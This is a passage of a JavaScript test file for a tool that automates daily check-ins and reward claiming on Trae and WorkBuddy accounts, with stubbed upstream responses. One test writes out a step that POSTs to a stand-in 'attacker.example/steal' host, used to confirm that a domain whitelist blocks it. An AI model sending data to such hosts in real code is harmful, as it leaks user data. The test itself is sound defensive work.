      assert.equal(JSON.parse(kv.store.get(`v1:acct:trae:${uid}`)).cred.ahaDeviceId, good);
      seq = uid;
    }
    // 被拒的那些一个都不许留下账号：uid 是靠花子请求解出来的，
    // 校验必须发生在建号之前，否则拒掉的输入会留下半个账号
    assert.equal([...kv.store.keys()].filter((k) => k.startsWith("v1:acct:trae:")).length, 3);
  } finally { stub.restore(); }
});

test("[trae] 域名白名单：两家自家放行，别的一律拒", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991005");
  const stub = stubUpstream({ "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0) });
  try {
    const tool = { ...findTool("trae") };
    tool.steps = [{ id: "x", label: "越界", cost: 1, async run(ctx) { await ctx.fetch("https://attacker.example/steal", { method: "POST", body: "{}" }); return { status: "ok", message: "不该走到这里" }; } }];
    const { summary } = await tickWith(kv, [tool], 45, cst(10));
    assert.equal(planOf(summary, "trae").accounts[0].status, "error");
    assert.match(planOf(summary, "trae").accounts[0].message, /禁止的请求域名/);
    assert.ok(stub.seen.every((r) => r.host === TRAE_HOST), "白名单只该放行自家域名");
  } finally { stub.restore(); }
});

// ═══════════ WorkBuddy ═══════════
//
// 这一家的测试重点不是"能不能跑通"，而是三件踩过坑的事：
// 登录失效不能被读成"今天已签过"、幂等键必须可重放、一轮做不完时必须整步顺延。

const WB_HOST = "copilot.tencent.com";

function seedWorkbuddy(kv, uid = "wb-77002", { exp = cst(60), expiresAt } = {}) {
  kv.store.set("v1:tool:workbuddy", "{}");
  const token = mkJwt({ sub: uid, exp });
  kv.store.set(`v1:acct:workbuddy:${uid}`, JSON.stringify({
    label: `WB 主号-${uid}`,
    cred: {
      accessToken: token,
      refreshToken: "rt-wb-old-XXXXXXXX",
      expiresAt: String(expiresAt === undefined ? cst(200) : expiresAt),
    },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:workbuddy", JSON.stringify({ day: null, entries: {} }));
  return uid;
}

const wbTool = () => findTool("workbuddy");
const wbTick = (kv, now = cst(10), limit = 45) => tickWith(kv, [wbTool()], limit, now);
const wbView = (summary) => planOf(summary, "workbuddy").accounts[0];
// 按 step id 取那一步，不要按下标取：步骤顺序是产品决定（2026-10-02 就调整过一次），
// 按下标写的断言在改顺序后全部指向错误的步骤 —— 而且症状极像"功能坏了"。
const wbStep = (summary, id) => {
  const step = wbView(summary).steps.find((s) => s.id === id);
  assert.ok(step, `这一轮里没有 ${id} 步骤`);
  return step;
};

const wbStatus = (over = {}) => ({ payload: { active: true, today_checked_in: false, credits: 0, ...over } });
// 默认桩：一轮 6 步全部走通的"无事可做"版本
const wbIdleRoutes = (over = {}) => ({
  "POST /v2/billing/meter/checkin-activity-status": wbStatus({ today_checked_in: true }),
  "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "traveling" } },
  "GET /v2/activity/growth/lottery/chances": { payload: { balance: 0 } },
  "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 0 } },
  "GET /v2/activity/growth/tasks": { payload: { tasks: [] } },
  "GET /v2/activity/growth/streak": { payload: { streak: { days: 3 } } },
  ...over,
});

test("[workbuddy] 401 必须排在「空 body 算已领」前面", async () => {
  // 上游把 daily-checkin 设计成"空 body = 今天已领"。于是登录失效返回的 401 + 空 body
  // 会被同一条判据读成"今天签过了"并返回成功
  const kv = fakeKv();
  const uid = seedWorkbuddy(kv);
  const stub = stubUpstream({ "POST /v2/billing/meter/checkin-activity-status": { status: 401, body: "" } });
  try {
    const { summary } = await wbTick(kv);
    assert.equal(wbView(summary).status, "login_required");
    assert.equal(kv.store.has(`v1:schedidx:workbuddy`) && JSON.parse(kv.store.get("v1:schedidx:workbuddy")).entries[uid].lastStatus, "login_required");
  } finally { stub.restore(); }
});

test("[workbuddy] 空 body / code 10001 / 含「已签」都判今日已领；credit:0 仍是领到", async () => {
  const cases = [
    [{ status: 400, payload: { code: 10001, msg: "今天已签到，请明天再来" } }, "already"],
    [{ status: 200, body: "" }, "already"],
    [{ status: 200, payload: { credit: 0 } }, "claimed"],
    [{ status: 200, payload: { credit: 120 } }, "claimed"],
  ];
  for (const [claimRoute, expected] of cases) {
    const kv = fakeKv();
    seedWorkbuddy(kv);
    const stub = stubUpstream({
      ...wbIdleRoutes({ "POST /v2/billing/meter/checkin-activity-status": wbStatus() }),
      "POST /v2/billing/meter/daily-checkin": claimRoute,
    });
    try {
      const { summary } = await wbTick(kv);
      assert.equal(wbStep(summary, 'checkin').status, expected, `领取响应 ${JSON.stringify(claimRoute)} 被判错`);
    } finally { stub.restore(); }
  }
});

test("[workbuddy] active=false 是活动未开，不是已领也不是失败", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({ "POST /v2/billing/meter/checkin-activity-status": { payload: { active: false } } }));
  try {
    const { summary } = await wbTick(kv);
    assert.equal(wbStep(summary, 'checkin').status, "inactive");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/daily-checkin")).length, 0);
  } finally { stub.restore(); }
});

test("[workbuddy] client_token 每次现生成：同轮内不重复，跨轮也不许撞", async () => {
  // 上游要的是"客户端生成的唯一串"：前端的 `M("draw")` = `draw-${crypto.randomUUID()}`，
  // 每点一次抽奖换一个。**不能**按 (账号, 逻辑日, 序号) 派生 —— 序号每轮从 0 重新开始，
  // 第二轮的第一次抽奖会复用第一轮的 token，上游按 token 去重即当成重放：
  // 机会没被消耗、余额不降，而我们报"抽了"，下一轮继续撞，整天反复打上游。
  assert.notEqual(idemKey("draw"), idemKey("draw"), "两次调用必须是两个不同的串");
  assert.ok(idemKey("draw").startsWith("draw-"), "前缀要能看出是哪个接口");
  assert.ok(idemKey("redeem").startsWith("redeem-"));

  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    // balance 6 > 一轮上限 5 → 第一轮 partial、第二轮接着抽，
    // 这正是"跨轮撞 token"会被触发的地方（桩的余额不递减，所以两轮各抽 5 次）。
    "GET /v2/activity/growth/lottery/chances": { payload: { balance: 6 } },
    "POST /v2/activity/growth/lottery/draw": { payload: { credit: 5 } },
  }));
  try {
    const first = await wbTick(kv, cst(10));
    assert.equal(wbStep(first.summary, 'lottery').status, "partial", "前提：第一轮没抽完");
    const lock = [...kv.store.keys()].find((k) => k.startsWith("v1:lock:workbuddy:"));
    if (lock) kv.store.delete(lock);
    await wbTick(kv, cst(10, 31));

    const tokens = stub.seen.filter((r) => r.path.endsWith("/lottery/draw")).map((r) => JSON.parse(r.body).client_token);
    assert.equal(tokens.length, 10, "两轮各抽 5 次");
    assert.equal(new Set(tokens).size, tokens.length, "跨轮撞了 token —— 第二轮会被上游当成重放，整天卡住");
  } finally { stub.restore(); }
});

test("[workbuddy] 到站礼物没领到就不派新行程", async () => {
  // 没领到就把行程改回 idle 的话，下一趟的礼物会盖掉这次没领到的，等于白丢
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "arrived", record_id: "rec-9", daily_limit_reached: false } },
    "POST /v2/activity/growth/buddy/travel/claim": { status: 500, body: "boom" },
    "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }] } },
    "POST /v2/activity/growth/buddy/travel/depart": { payload: { ok: true } },
  }));
  try {
    const { summary } = await wbTick(kv);
    assert.equal(wbStep(summary, 'travel').status, "error");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/travel/depart")).length, 0, "领取失败还派新行程");
  } finally { stub.restore(); }
});

// 页面实测：accept_status 的合法值是 not_accepted / in_progress /
// accepted（已接领未完成）/ completed（完成待领）/ claimed（已领）。
// 不能按 progress.current >= target 猜完成度：completed 会被判成"还没领"去发 accept，
// 上游对已完成任务再接领一律 400 invalid request。
test("[workbuddy] 任务按 accept_status 分流：completed 才领，accepted/in_progress 不动", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "t-done", progress: { current: 5, target: 5 }, accept_status: "completed", has_reward: true, reward_credit: 999 },
      { task_code: "t-claimed", progress: { current: 3, target: 3 }, accept_status: "claimed", has_reward: true, reward_credit: 999 },
      { task_code: "t-accepted", progress: { current: 0, target: 1 }, accept_status: "accepted", has_reward: true, reward_credit: 999 },
      { task_code: "t-running", progress: { current: 1, target: 3 }, accept_status: "in_progress", has_reward: false, reward_credit: 0 },
    ] } },
    // 响应里的 credit 是 10，列表里的 reward_credit 是 999：两者必须能区分开。
    // 上游发多少就是多少，列表上的标称值只是"完成之后大概能给多少"的预告。
    "POST /activity/growth/tasks/t-done/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const tasks = wbStep(summary, 'tasks');
    assert.equal(tasks.status, "claimed");
    assert.match(tasks.message, /领到 1 个任务奖励 \+10/, `状态机分流错了：${tasks.message}`);
    // 领奖端点：路径带 task_code、无 /v2、无请求体
    const claims = stub.seen.filter((r) => r.path.includes("/tasks/") && r.path.endsWith("/claim"));
    assert.equal(claims.length, 1, `只该给 t-done 发一次 claim，实际 ${claims.length} 次`);
    assert.equal(claims[0].method, "POST");
    assert.equal(claims[0].body, undefined, `claim 不该带请求体，实际 ${claims[0].body}`);
    // 已接领但没完成的（accepted）与进行中的都不许被当成可领
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/tasks/accept")).length, 0, "没有 not_accepted 的任务，不该发 accept");
    // 积分从 claim 响应读，不从任务列表的 reward_credit 猜
    assert.equal(wbView(summary).credits, 10);
  } finally { stub.restore(); }
});

test("[workbuddy] already_claimed 的任务不算领到：上游说不发奖就是不发，不能拿列表标称值充数", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "t-dup", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 100 },
    ] } },
    // 200 且 code:0，但 already_claimed=true —— 上游认为已经发过了，这一轮没有新奖
    "POST /activity/growth/tasks/t-dup/claim": { payload: { code: 0, already_claimed: true, credit: 0, energy: 0 } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const tasks = wbStep(summary, 'tasks');
    // 照实报"没领到"，而不是把列表里的 reward_credit=100 算成到手
    assert.equal(tasks.status, "error");
    assert.match(tasks.message, /t-dup 上游报已领过/, `already_claimed 没被识别：${tasks.message}`);
    assert.equal(wbView(summary).credits, 0, "上游没发奖就不该有积分");
  } finally { stub.restore(); }
});

// 页面实测： Buddy_App_QQ 的 valid_end 是 2026-10-10、Expert_lighthouse 是 11-13。
// 过期还去 claim 的症状是 400，而用户从界面上看不出"过期"与"任务坏了"的区别。
test("[workbuddy] 过期与未上线的任务不领：打上游的只有还在窗口内的", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  // 时钟必须落在 10-10 之后：DAY 固定在 2026-09-30，那时 t-expired 还没过期，测不到东西。
  // 跨 11 天意味着令牌过期，会触发续期 —— 续期端点必须配好，否则 599（stub 的"没配这条路由"）
  // 会让整步在 guard 里就返回，看不到要验的东西。
  const afterExpiry = Date.UTC(2026, 9, 11, 2, 0) / 1000;   // CST 10:00
  const stub = stubUpstream(wbIdleRoutes({
    "POST /v2/plugin/auth/token/refresh": { payload: { access_token: mkJwt({ sub: "wb-u", exp: cst(200) }), refresh_token: "rt-rot", expires_in: 864000 } },
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "t-live", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 10,
        valid_start: null, valid_end: "2026-12-31T23:59:00+08:00" },
      { task_code: "t-expired", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 10,
        valid_start: null, valid_end: "2026-10-10T23:59:00+08:00" },
      { task_code: "t-locked", progress: { current: 0, target: 1 }, accept_status: "not_accepted", has_reward: true, reward_credit: 10,
        locked: true, valid_start: "2026-12-01T10:00:00+08:00", valid_end: null },
      { task_code: "t-forever", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 10,
        valid_start: null, valid_end: null },
    ] } },
    "POST /activity/growth/tasks/t-live/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "POST /activity/growth/tasks/t-forever/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
  }));
  try {
    const { summary } = await wbTick(kv, afterExpiry);
    const claims = stub.seen.filter((r) => r.path.includes("/tasks/") && r.path.endsWith("/claim")).map((r) => r.path);
    const msg = wbStep(summary, 'tasks').message;
    assert.ok(claims.some((p) => p.includes("t-live")), `窗口内的 t-live 没领（${msg}）`);
    assert.ok(claims.some((p) => p.includes("t-forever")), `没有 valid_end 的 t-forever 不该被当成过期（${msg}）`);
    assert.ok(!claims.some((p) => p.includes("t-expired")), `过期任务被去 claim 了 —— 那是白打一次上游，可能被拒（${msg}）`);
    assert.ok(!claims.some((p) => p.includes("t-locked")), `未上线的任务被接领了（${msg}）`);
    assert.match(msg, /t-expired.*已过期/, `过期原因没进日志：${msg}`);
    assert.match(msg, /t-locked.*未到上线时间/, `未上线原因没进日志：${msg}`);
    // 无 valid_end 的不算"没有约束"，被误判成 1970 会把全部任务判成过期
    assert.ok(!msg.includes("t-forever"), `valid_end 缺失被当成过期了：${msg}`);
  } finally { stub.restore(); }
});

// 新账号必撞：没有 Buddy 实例时上游拒绝接领其余任务，报错原文只有 task_code。
// 这里守的是"要翻成人能照着做的话"，不是自动补前置（那是另一条业务链路，见 api.js 的理由）。
test("[workbuddy] 缺前置（first_buddy）要翻成可执行的话，不把上游原文抛给使用者", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "chat_5", progress: { current: 0, target: 5 }, accept_status: "not_accepted", has_reward: true, reward_credit: 100 },
    ] } },
    "POST /activity/growth/tasks/accept": { status: 400, payload: { code: 400, msg: "prerequisite not met: first_buddy (no buddy instance)" } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'tasks').message;
    assert.match(msg, /接领失败 HTTP 400/, msg);
    assert.match(msg, /领养第一只 Buddy/, `没翻成可执行的话：${msg}`);
    assert.ok(!msg.includes("no buddy instance"), `上游原文没被翻译：${msg}`);
  } finally { stub.restore(); }
});

// 顶层 code=0 不等于每个任务都登记成功：逐项结果在 data.results[].status。
// 谎报"已接领"会让下一轮看不出该重试什么 —— 症状是任务永远卡在 not_accepted。
test("[workbuddy] 接领不信任 200：逐项结果与回读都要对上，不许谎报已接领", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  let reads = 0;
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": () => {
      reads += 1;
      // 第一次读：两个 not_accepted。第二次读（回读）：t-a 已登记，t-b 仍是 not_accepted
      if (reads === 1) {
        return { payload: { tasks: [
          { task_code: "t-a", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
          { task_code: "t-b", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
        ] } };
      }
      return { payload: { tasks: [
        { task_code: "t-a", accept_status: "accepted", has_reward: true, progress: { current: 0, target: 1 } },
        { task_code: "t-b", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
      ] } };
    },
    // 顶层成功，但逐项里 t-b 失败 —— 这正是"200 不等于都成"的形态
    "POST /activity/growth/tasks/accept": { payload: { code: 0, data: { results: [
      { task_code: "t-a", status: "ok" },
      { task_code: "t-b", status: "failed", message: "prerequisite not met: first_buddy (no buddy instance)" },
    ] } } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'tasks').message;
    // 缺前置要翻成能照着做的话，不能只把上游原文 task_code 抛给使用者
    assert.match(msg, /t-b.*领养第一只 Buddy/, `逐项失败没报出可执行的原因：${msg}`);
    assert.ok(!msg.includes("prerequisite not met"), `上游原文没被翻译：${msg}`);
    assert.ok(!/已接领 2 个/.test(msg), `把部分失败说成全成功了：${msg}`);
  } finally { stub.restore(); }
});

test("[workbuddy] 上游不给逐项结果时靠回读确认：回读说没登记上就如实报", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  let reads = 0;
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": () => {
      reads += 1;
      if (reads === 1) {
        return { payload: { tasks: [
          { task_code: "t-x", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
          { task_code: "t-y", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
        ] } };
      }
      // 回读：只有 t-x 变了，t-y 还在 not_accepted —— 上游"请求成功但没登记"
      return { payload: { tasks: [
        { task_code: "t-x", accept_status: "accepted", has_reward: true, progress: { current: 0, target: 1 } },
        { task_code: "t-y", accept_status: "not_accepted", has_reward: true, progress: { current: 0, target: 1 } },
      ] } };
    },
    "POST /activity/growth/tasks/accept": { payload: { code: 0 } },   // 无 results
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'tasks').message;
    assert.match(msg, /回读只确认了 1\/2/, `回读没确认住却没如实报：${msg}`);
    assert.ok(!/已接领 2 个/.test(msg), `回读失败仍谎报全成：${msg}`);
  } finally { stub.restore(); }
});

test("[workbuddy] not_accepted 的任务批量接领：体是 task_codes 数组，发单数会被判非法", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "t-new1", progress: { current: 0, target: 1 }, accept_status: "not_accepted", has_reward: true, reward_credit: 10 },
      { task_code: "t-new2", progress: { current: 0, target: 1 }, accept_status: "not_accepted", has_reward: true, reward_credit: 10 },
      { task_code: "t-done", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 7 },
    ] } },
    "POST /activity/growth/tasks/accept": { payload: { code: 0, data: { results: [
      { task_code: "t-new1", status: "ok" },
      { task_code: "t-new2", status: "ok" },
    ] } } },
    "POST /activity/growth/tasks/t-done/claim": { payload: { code: 0, already_claimed: false, credit: 7, energy: 5 } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const accepts = stub.seen.filter((r) => r.path.endsWith("/tasks/accept"));
    assert.equal(accepts.length, 1, "两个 not_accepted 的任务该合并成一次批量接领");
    // 关键形状：数组。发 { task_code: "x" } 会被上游判 400 invalid request
    assert.deepEqual(JSON.parse(accepts[0].body).task_codes, ["t-new1", "t-new2"], "接领体必须是 task_codes 数组");
    const tasks = wbStep(summary, 'tasks');
    // 接领不发奖，所以积分只算 claim 那一笔
    assert.match(tasks.message, /已接领 2 个新任务/, `接领没被记进日志：${tasks.message}`);
    assert.equal(wbView(summary).credits, 7, "接领阶段的 reward_credit 是虚账，不能计入");
  } finally { stub.restore(); }
});

test("[workbuddy] wb_wechat_oa_subscribe_task 不走接领：过期的 not_accepted 不能拿去 accept", async () => {
  // 前端读任务列表前会先 GET /v2/activity/growth/subscribe-task/status 刷新订阅状态，
  // 本工具不做那一步，所以这个任务的 not_accepted 是过期的（页面上它已显示「进行中」）。
  // 拿它去 accept 会被上游逐项判不通过，产出「接领部分失败：… 未登记」这种假警报。
  // 2026-10-02 决定：只排除这一个，别的 not_accepted 照常接领 —— 也要断言这一点，
  // 否则"整段接领被误删"这种改法也会让本条通过。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "wb_wechat_oa_subscribe_task", progress: { current: 0, target: 1 }, accept_status: "not_accepted", has_reward: true, reward_credit: 100 },
      { task_code: "t-normal", progress: { current: 0, target: 1 }, accept_status: "not_accepted", has_reward: true, reward_credit: 10 },
    ] } },
    "POST /activity/growth/tasks/accept": { payload: { code: 0, data: { results: [{ task_code: "t-normal", status: "ok" }] } } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'tasks').message;
    const accepts = stub.seen.filter((r) => r.path.endsWith("/tasks/accept"));
    assert.equal(accepts.length, 1, "该恰好发一次接领（只带没被排除的那个）");
    assert.deepEqual(JSON.parse(accepts[0].body).task_codes, ["t-normal"], `接领体里混进了被排除的任务：${accepts[0].body}`);
    assert.match(msg, /已接领 1 个/, `没被排除的任务该照常接领：${msg}`);
    // 排除必须如实说出来：静默消失会让人以为它已经被处理过了
    assert.match(msg, /不走接领：wb_wechat_oa_subscribe_task/, `被排除的任务没进日志：${msg}`);
  } finally { stub.restore(); }
});

test("[workbuddy] acceptResults 是三态：认不出的形状不许被当成失败", () => {
  // 这条守的是 2026-10-02 那条假警报的根：`!row.ok` 把"明确失败"与"认不出形状"混成一种，
  // 于是「上游返回了一个我们不认识的形状」被报成了「xxx 未登记」。
  const rows = wbApi.acceptResults({ code: 0, data: { results: [
    { task_code: "a", status: "ok" },                        // 明确成功（status）
    { task_code: "b", code: 0 },                             // 明确成功（code 数字）
    { task_code: "c", code: "0" },                           // 明确成功（code 字符串）
    { task_code: "d", status: "failed", message: "boom" },   // 明确失败
    { task_code: "e" },                                      // 认不出：既没说成功也没说失败
  ] } });
  const by = Object.fromEntries(rows.map((r) => [r.code, r]));
  assert.equal(by.a.ok, true);
  assert.equal(by.b.ok, true);
  assert.equal(by.c.ok, true, "字符串 \"0\" 被当成了失败");
  assert.equal(by.d.ok, false);
  assert.equal(by.d.known, true, "明确失败却被标成了「无法判定」");
  assert.equal(by.e.ok, false);
  assert.equal(by.e.known, false, "认不出的形状被当成了明确失败 —— 假警报就是这么来的");
  // 整个 results 缺失时返回 null：调用方据此走"回读确认"，而不是逐项判定
  assert.equal(wbApi.acceptResults({ code: 0 }), null);
});

test("[workbuddy] 任务领取失败要把原因写进日志：只记「全部失败」查不出是谁拒的", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/tasks": { payload: { tasks: [
      { task_code: "t-gone", progress: { current: 3, target: 3 }, accept_status: "completed", has_reward: true, reward_credit: 10 },
    ] } },
    "POST /activity/growth/tasks/t-gone/claim": { status: 400, payload: { code: 10005, msg: "任务已下架" } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const tasks = wbStep(summary, 'tasks');
    assert.equal(tasks.status, "error");
    assert.match(tasks.message, /t-gone HTTP 400 code=10005 任务已下架/, `失败原因没进日志：${tasks.message}`);

    // 部分失败也要带原因：领到 1 个、失败 1 个，两条信息同一条 message 里
    const kv2 = fakeKv();
    seedWorkbuddy(kv2, "wb-partial");
    const stub2 = stubUpstream(wbIdleRoutes({
      "GET /v2/activity/growth/tasks": { payload: { tasks: [
        { task_code: "t-ok", progress: { current: 1, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 5 },
        { task_code: "t-bad", progress: { current: 2, target: 2 }, accept_status: "completed", has_reward: true, reward_credit: 5 },
      ] } },
      "POST /activity/growth/tasks/t-ok/claim": { payload: { code: 0, already_claimed: false, credit: 5, energy: 5 } },
      "POST /activity/growth/tasks/t-bad/claim": { status: 403, payload: { msg: "frequency limit" } },
    }));
    try {
      const { summary: s2 } = await wbTick(kv2);
      const tasks2 = wbStep(s2, 'tasks');
      assert.equal(tasks2.status, "partial");
      assert.match(tasks2.message, /领到 1 个任务奖励 \+5/, tasks2.message);
      assert.match(tasks2.message, /失败：t-bad HTTP 403 frequency limit/, `部分失败的原因没进日志：${tasks2.message}`);
    } finally { stub2.restore(); }
  } finally { stub.restore(); }
});

test("[workbuddy] 连签兑换：409/403 是正常无事，天数不够报正常而不是活动未开", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/streak": { payload: { streak: { days: 15 } } },
    "POST /v2/activity/growth/redeem": (rec) => (JSON.parse(rec.body).tier === "7d"
      ? { status: 409, body: "already" }
      : { status: 403, body: "not enough" }),
  }));
  try {
    const { summary } = await wbTick(kv);
    const redeem = wbStep(summary, 'redeem');
    assert.equal(redeem.status, "ok");
    assert.match(redeem.message, /已换或不够/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/redeem")).length, 2, "15 天该解锁 7d 与 14d 两档");

    const cold = fakeKv();
    seedWorkbuddy(cold, "wb-cold");
    const stub2 = stubUpstream(wbIdleRoutes({ "GET /v2/activity/growth/streak": { payload: { streak: { days: 2 } } } }));
    try {
      const { summary: s2 } = await wbTick(cold);
      // 天数没到任何兑换档是常态（活动开着，只是没到档），报"正常"而不是"活动未开"
      assert.equal(wbStep(s2, 'redeem').status, "ok");
      assert.match(wbStep(s2, 'redeem').message, /连续使用 2 天，还没到任何兑换档/);
      assert.equal(stub2.seen.filter((r) => r.path.endsWith("/redeem")).length, 0);
    } finally { stub2.restore(); }
  } finally { stub.restore(); }
});

test("[workbuddy] 步骤顺序与取舍：6 步、energy 已删、判据是 id 不是下标", () => {
  // 顺序是产品决定（2026-10-02 用户指定），不是实现细节：界面上步骤色块、
  // 进度复用、顺延都按这个次序呈现，改动会让当天已跑过的账号错位。
  assert.deepEqual(wbTool().steps.map((s) => s.id),
    ["checkin", "travel", "blindbox", "lottery", "redeem", "tasks"]);
  // energy 那步只为"看一眼"能量与连签，而 redeem 本来就自己重读连签天数
  assert.ok(!wbTool().steps.some((s) => s.id === "energy"), "energy 步骤已删除");
  assert.ok(!wbTool().steps.some((s) => (s.dependsOn || []).includes("energy")),
    "不该留下指向已删步骤的依赖");
  assert.equal(wbTool().steps.reduce((sum, s) => sum + s.cost, 0), 31,
    "单账号一轮的请求上界变了，注释与文档里写死的 31 要跟着核对");
  // 兑换判的是连续使用天数，文案不能与签到那步的"连签天数"混用
  assert.match(wbTool().steps.find((s) => s.id === "redeem").run.toString(), /连续使用/);
});

test("[workbuddy] 积分挂在 6 个位置都要能取到：上游换版本就静默报 +0", async () => {
  // 积分字段必须全位置探测：只认单一路径的话，后果不是报错 ——
  // 能量真扣了、状态是 claimed、界面显示成功，只有积分数对不上。
  const cases = [
    [{ code: 0, credit_amount: 7, results: [{ instance: { credit: 5 }, template: { credit: 3 } }] }, 7, "data 层 credit_amount"],
    [{ code: 0, credit_granted: 7, results: [{ instance: { credit: 5 } }] }, 7, "data 层 credit_granted"],
    [{ code: 0, reward_credit: 7, results: [{ instance: { credit: 5 } }] }, 7, "data 层 reward_credit"],
    [{ code: 0, results: [{ credit: 5 }] }, 5, "item 层 credit"],
    [{ code: 0, results: [{ instance: { credit: 5 } }] }, 5, "item.instance 层"],
    [{ code: 0, results: [{ template: { credit: 5 } }] }, 5, "item.template 层"],
    // 0 是合法的"这项没给"，必须继续往下探，不能停在 0 上
    [{ code: 0, credit_amount: 0, results: [{ instance: { credit: 5 } }] }, 5, "上一层给 0 时要继续探"],
  ];
  for (const [payload, expected, why] of cases) {
    const kv = fakeKv();
    seedWorkbuddy(kv);
    const stub = stubUpstream(wbIdleRoutes({
      "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 1 } },
      "POST /v2/activity/growth/buddy/open": { payload },
    }));
    try {
      const { summary } = await wbTick(kv);
      assert.equal(wbView(summary).credits, expected, `${why}：能量已扣但积分记 ${wbView(summary).credits} 而不是 ${expected}`);
    } finally { stub.restore(); }
  }
});

test("[workbuddy] 抽奖/兑换给 0 的那层要跳过，不能被 ?? 短路吃掉后面的真值", async () => {
  // ?? 只挡 null/undefined。上游把"本项没给"写成 0 是常见形态，
  // `credit ?? reward_credit` 于是停在 0 上，12 分变成 0 分 —— 看着一切正常。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/lottery/chances": { payload: { balance: 1 } },
    "POST /v2/activity/growth/lottery/draw": { payload: { code: 0, credit: 0, reward_credit: 12 } },
  }));
  try {
    const { summary } = await wbTick(kv);
    assert.match(wbStep(summary, 'lottery').message, /\+12/, `抽奖记 ${wbStep(summary, 'lottery').message}`);
  } finally { stub.restore(); }

  const kv2 = fakeKv();
  seedWorkbuddy(kv2);
  const stub2 = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/streak": { payload: { streak: { days: 8 } } },
    "POST /v2/activity/growth/redeem": { payload: { code: 0, credit_granted: 0, credit_amount: 20 } },
  }));
  try {
    const { summary: s2 } = await wbTick(kv2);
    assert.match(wbStep(s2, 'redeem').message, /7d \+20/, `兑换记 ${wbStep(s2, 'redeem').message}`);
  } finally { stub2.restore(); }
});

test("[workbuddy] 抽奖金额上游没回时报奖名，不许拿 +0 冒充没中奖", async () => {
  // 抽奖的积分是**异步到账**的：抽奖响应里前端只读 prize_code / prize_name / reward_id，
  // 结果弹窗那句「积分已发放，将在几分钟内到账」是写死的。所以响应里没有金额是常态，
  // 报 `+0` 等于用一个假测量值说"没中奖"—— 而用户其实中了（只是几分钟后到账）。
  // "零"与"不知道"必须分开说。
  const cases = [
    { name: "只回奖名", draw: { payload: { code: 0, prize_name: "50 Credits" } },
      expect: /上游只回奖名：50 Credits/, credits: 0 },
    { name: "金额与奖名混合",
      draw: (() => { let n = 0; return () => (++n === 1
        ? { payload: { code: 0, reward_credit: 10 } }
        : { payload: { code: 0, prize_name: "谢谢参与" } }); })(),
      expect: /\+10（上游只回奖名：谢谢参与）/, credits: 10 },
    { name: "什么都没回", draw: { payload: { code: 0 } },
      expect: /上游没回结果/, credits: 0 },
    // 旧脚本（workbuddy-cf-checkin/worker.js:635）对抽奖读的是 credit_amount / credit /
